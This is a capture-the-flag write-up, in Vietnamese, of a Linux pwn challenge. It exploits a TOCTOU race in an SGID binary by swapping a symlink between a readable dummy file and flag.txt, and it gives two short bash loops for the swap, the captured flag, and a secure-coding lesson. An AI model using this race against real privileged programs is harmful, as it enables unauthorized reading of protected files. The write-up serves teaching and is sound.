# [Write-up] The Asymptote

## 1. Thông tin bài toán
- **Tên bài:** The Asymptote (Tiệm cận)
- **Thể loại:** Pwn / Linux Exploitation
- **Gợi ý:** Nghịch lý Zeno về việc không bao giờ chạm tới đích vì luôn phải đi qua nửa quãng đường còn lại.
- **Mục tiêu:** Đọc file `flag.txt` bằng file thực thi `challenge`.

## 2. Phân tích (Enumeration)
Khi kết nối qua `nc`, ta liệt kê các file:
```bash
ctf@machine:~$ ls -la
-r-xr-s--x 1 root flag_group 8616 challenge
-r--r----- 1 root flag_group   57 flag.txt
-r--r--r-- 1 root flag_group   96 welcome.txt
```
**Nhận xét:**
*   `flag.txt`: Chỉ có `root` và nhóm `flag_group` mới có quyền đọc.
*   `challenge`: Có quyền **SGID** (`s` ở nhóm). Điều này có nghĩa là khi chạy, chương trình sẽ có quyền của nhóm `flag_group`, giúp nó có khả năng đọc được `flag.txt`.
*   **Hành vi:** Qua thử nghiệm, chương trình này bỏ qua mọi tham số đầu vào và luôn mặc định tìm đọc file `welcome.txt` trong thư mục hiện hành.

## 3. Lỗ hổng (Vulnerability)
Chương trình thực hiện hai bước kiểm tra an ninh trước khi in nội dung file:
1.  **Check:** Sử dụng hàm `access("welcome.txt", R_OK)` để kiểm tra xem người dùng hiện tại (`ctf`) có quyền đọc file này không.
2.  **Use:** Nếu bước 1 vượt qua, nó mới dùng hàm `open()` và `read()` để in nội dung.

Đây là lỗ hổng kinh điển mang tên **TOCTOU (Time-of-Check to Time-of-Use)**. Có một khoảng trễ cực nhỏ giữa lúc chương trình kiểm tra quyền và lúc nó thực sự mở file.

## 4. Khai thác (Exploitation)
Chúng ta không thể sửa nội dung `welcome.txt` vì nó thuộc về root, nhưng chúng ta có quyền ghi trên thư mục hiện tại (`.`). Do đó, ta có thể xóa `welcome.txt` và tạo một liên kết mềm (Symlink) cùng tên.

Chiến thuật **Race Condition**:
1.  Tạo một vòng lặp liên tục tráo đổi liên kết `welcome.txt` giữa:
    *   `dummy.txt` (File ta có quyền đọc $\rightarrow$ để vượt qua bước **Check**).
    *   `flag.txt` (File ta muốn đọc $\rightarrow$ để đánh lừa bước **Use**).
2.  Chạy chương trình `challenge` liên tục cho đến khi khoảnh khắc "tráo bài" khớp chính xác với khoảng trễ của CPU.

### Script khai thác:
**Bước 1: Script tráo đổi (swap.sh)**
```bash
while true; do
    ln -sf dummy.txt welcome.txt
    ln -sf flag.txt welcome.txt
done
```

**Bước 2: Script thực thi (exploit.sh)**
```bash
while true; do
    ./challenge | grep "IIITL"
done
```

## 5. Giải thích cái tên "The Asymptote"
Cái tên này ám chỉ logic đọc file của chương trình. Thay vì đọc toàn bộ file một lần, nó đọc theo kiểu tiệm cận:
*   Lần 1: Đọc $1/2$ file.
*   Lần 2: Đọc $1/2$ của phần còn lại.
*   ...
*   Kết quả: Nó sẽ đọc được gần như toàn bộ file nhưng luôn dừng lại khi chiều dài còn lại là 1 byte (vì $1/2$ của 1 trong số nguyên là 0).

Trong bài này, Flag được thiết kế đủ ngắn hoặc có các ký tự đệm để việc mất byte cuối không ảnh hưởng đến nội dung chính, hoặc đơn giản cái tên chỉ là một "rabbit hole" (bẫy) để hướng người chơi nghĩ về độ dài chuỗi thay vì Race Condition.

## 6. Kết quả
Sau vài giây chạy script, Race Condition xảy ra thành công:
**Flag:** `IIITL{4cc355_ch3ck_p4553d_bu7_f1l3_5w4pp3d_1defc357dc25}`

---
**Bài học rút ra:** Không bao giờ sử dụng `access()` để kiểm tra quyền trước khi `open()` trong các chương trình có đặc quyền cao (SUID/SGID). Thay vào đó, hãy thực hiện `open()` trực tiếp và xử lý lỗi nếu quyền bị từ chối.